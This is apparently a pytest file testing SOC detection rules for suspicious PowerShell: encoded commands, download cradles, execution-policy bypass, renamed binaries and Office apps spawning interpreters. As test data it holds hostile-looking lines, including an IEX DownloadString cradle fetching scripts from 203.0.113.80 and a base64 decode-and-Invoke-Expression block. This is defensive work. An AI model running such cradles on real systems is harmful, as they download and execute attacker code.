"""Scenario 2 rules: PY-PS-001 command lines, PY-PS-002 script blocks, PY-PS-003 Office parents.

The PowerShell text in these tests is only data for the rules; nothing here runs it.
"""

import pytest
from builders import CMD, EXPLORER, POWERSHELL, encode, only, process, process_4688, script_block

from soc_engine.rules.powershell import (
    OfficeSpawnsInterpreter,
    SuspiciousPowerShellCommand,
    SuspiciousScriptBlock,
    decode_encoded_command,
    powershell_parameter,
    powershell_parameters,
)

WINWORD = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
CRADLE = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.80/a.ps1')"


def detect_command(command_line: str, **fields) -> list:
    event = process(at=0, image=fields.pop("image", POWERSHELL), command_line=command_line, **fields)
    return SuspiciousPowerShellCommand().detect([event])


@pytest.mark.parametrize(
    ("word", "expected"),
    [
        ("-e", "encodedcommand"),
        ("-enc", "encodedcommand"),
        ("-EncodedCommand", "encodedcommand"),
        ("-ec", "encodedcommand"),
        ("/enc", "encodedcommand"),
        ("\u2013enc", "encodedcommand"),  # en dash
        ("--enc", "encodedcommand"),
        ("-ex", "executionpolicy"),
        ("-ep", "executionpolicy"),
        ("-w", "windowstyle"),
        ("-nop", "noprofile"),
        ("-no", None),  # ambiguous: -NoProfile, -NonInteractive, -NoLogo, -NoExit
        ("-x", None),
        ("enc", None),  # no dash: not a parameter
    ],
)
def test_powershell_parameter_short_forms(word, expected):
    assert powershell_parameter(word) == expected


def test_powershell_parameters_stop_at_command():
    found = powershell_parameters('powershell.exe -NoP -W Hidden -c "Write-Output -enc"')

    assert found == {"noprofile": "", "windowstyle": "Hidden", "command": "Write-Output -enc"}


def test_decode_encoded_command():
    assert decode_encoded_command(encode("Write-Output 'test'")) == "Write-Output 'test'"
    assert decode_encoded_command(encode("Get-Date").rstrip("=")) == "Get-Date"  # padding dropped
    assert decode_encoded_command("not base64!") is None


def test_encoded_powershell_fires_and_shows_decoded_text():
    alert = only(detect_command(f"powershell.exe -NoP -W Hidden -enc {encode('Write-Output synthetic-test')}"))

    assert alert.base_severity == "medium"
    assert alert.mitre == ("T1059.001", "T1027.010", "T1564.003")
    assert "-EncodedCommand used; decoded: Write-Output synthetic-test" in alert.reasons
    assert alert.entities["user"] == "LAB\\alice"
    assert alert.entities["parent_process"] == EXPLORER
    assert alert.entities["logon_id"] == "0x4a1b2c"


@pytest.mark.parametrize(
    "flag", ["-e", "-en", "-EncodedCommand", "-ec", "/enc", "\u2013enc", "\u2014EncodedCommand", "\u2015e"]
)
def test_encoded_parameter_variants_all_fire(flag):
    assert len(detect_command(f"powershell {flag} {encode('Get-Date')}")) == 1


def test_download_cradle_fires_high():
    alert = only(detect_command(f'powershell.exe -nop -c "{CRADLE}"'))

    assert alert.base_severity == "high"
    assert alert.mitre == ("T1059.001", "T1105")
    assert alert.entities["url"] == "http://203.0.113.80/a.ps1"


def test_download_cradle_inside_encoded_command_is_found():
    alert = only(detect_command(f"powershell -enc {encode(CRADLE)}"))

    assert alert.base_severity == "high"
    assert alert.mitre == ("T1059.001", "T1027.010", "T1105")
    assert alert.entities["url"] == "http://203.0.113.80/a.ps1"


def test_hidden_window_with_policy_bypass_fires():
    command = (
        "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden "
        "-File C:\\Users\\alice\\AppData\\Local\\Temp\\x.ps1"
    )
    alert = only(detect_command(command))

    assert alert.mitre == ("T1059.001", "T1564.003")
    assert "hidden window with execution policy bypass" in alert.summary


def test_renamed_powershell_found_by_original_file_name():
    alert = only(
        detect_command(
            f"notepad.exe -enc {encode('Get-Date')}",
            image="C:\\Users\\alice\\AppData\\Local\\Temp\\notepad.exe",
            original_file_name="PowerShell.EXE",
        )
    )

    assert "PowerShell renamed to notepad.exe (OriginalFileName PowerShell.EXE)" in alert.reasons


@pytest.mark.parametrize(
    "command",
    [
        "powershell.exe -NoProfile -Command Get-Date",
        "powershell.exe -ExecutionPolicy Bypass -File C:\\Scripts\\inventory.ps1",
        "powershell.exe -WindowStyle Hidden -File C:\\Scripts\\logon.ps1",
        'powershell.exe -c "Invoke-WebRequest https://example.com/report.csv -OutFile report.csv"',
    ],
)
def test_ordinary_powershell_is_quiet(command):
    assert detect_command(command) == []


def test_other_programs_with_similar_flags_are_quiet():
    assert detect_command("ffmpeg.exe -e x -w hidden", image="C:\\Tools\\ffmpeg.exe") == []


def test_sysmon_and_4688_records_of_one_start_give_one_alert():
    command = f"powershell.exe -enc {encode('Get-Date')}"
    events = [
        process(at=0, image=POWERSHELL, command_line=command, pid=4242),
        process_4688(at=1, image=POWERSHELL, command_line=command, pid=4242),
    ]

    alert = only(SuspiciousPowerShellCommand().detect(events))

    assert [event.source for event in alert.evidence] == ["sysmon", "security"]


def test_script_block_download_cradle_fires():
    text = "$c = New-Object Net.WebClient\n$s = $c.DownloadString('http://203.0.113.80/stage2.ps1')\nIEX $s"

    alert = only(SuspiciousScriptBlock().detect([script_block(at=0, text=text)]))

    assert alert.base_severity == "high"
    assert alert.mitre == ("T1059.001", "T1105")
    assert alert.entities["url"] == "http://203.0.113.80/stage2.ps1"


def test_script_block_decode_and_run_fires():
    text = "$b = [Convert]::FromBase64String($data)\nInvoke-Expression ([Text.Encoding]::Unicode.GetString($b))"

    alert = only(SuspiciousScriptBlock().detect([script_block(at=0, text=text)]))

    assert alert.mitre == ("T1059.001", "T1140")


@pytest.mark.parametrize(
    "text",
    [
        "Get-ChildItem C:\\Logs -Filter *.log | Remove-Item",
        "Invoke-WebRequest -Uri https://example.com/data.json -OutFile data.json",
        "$bytes = [Convert]::FromBase64String($certificate)",
    ],
)
def test_ordinary_script_blocks_are_quiet(text):
    assert SuspiciousScriptBlock().detect([script_block(at=0, text=text)]) == []


@pytest.mark.parametrize(
    ("child", "command", "technique"),
    [
        (POWERSHELL, "powershell.exe -nop -c Get-Date", "T1059.001"),
        (CMD, "cmd.exe /c whoami", "T1059.003"),
        ("C:\\Windows\\System32\\wscript.exe", "wscript.exe C:\\Users\\alice\\Downloads\\invoice.js", "T1059.007"),
        ("C:\\Windows\\System32\\mshta.exe", "mshta.exe C:\\Users\\alice\\Downloads\\page.hta", "T1218.005"),
    ],
)
def test_office_starting_an_interpreter_fires(child, command, technique):
    event = process(at=0, image=child, command_line=command, parent_image=WINWORD)

    alert = only(OfficeSpawnsInterpreter().detect([event]))

    assert alert.mitre == ("T1204.002", technique)
    assert alert.base_severity == "high"
    assert alert.entities["parent_process"] == WINWORD


def test_office_starting_other_programs_is_quiet():
    monitoring_agent = "C:\\Program Files\\Microsoft Monitoring Agent\\Agent\\MonitoringHost.exe"
    events = [
        process(at=0, image="C:\\Windows\\splwow64.exe", command_line="splwow64.exe 8192", parent_image=WINWORD),
        process(at=1, image=POWERSHELL, command_line="powershell.exe", parent_image=EXPLORER, pid=4300),
        process(
            at=2,
            image="C:\\Windows\\System32\\cscript.exe",
            command_line='cscript.exe /nologo "MonitorKnowledgeDiscovery.vbs"',
            parent_image=monitoring_agent,
            pid=4400,
        ),
    ]

    assert OfficeSpawnsInterpreter().detect(events) == []
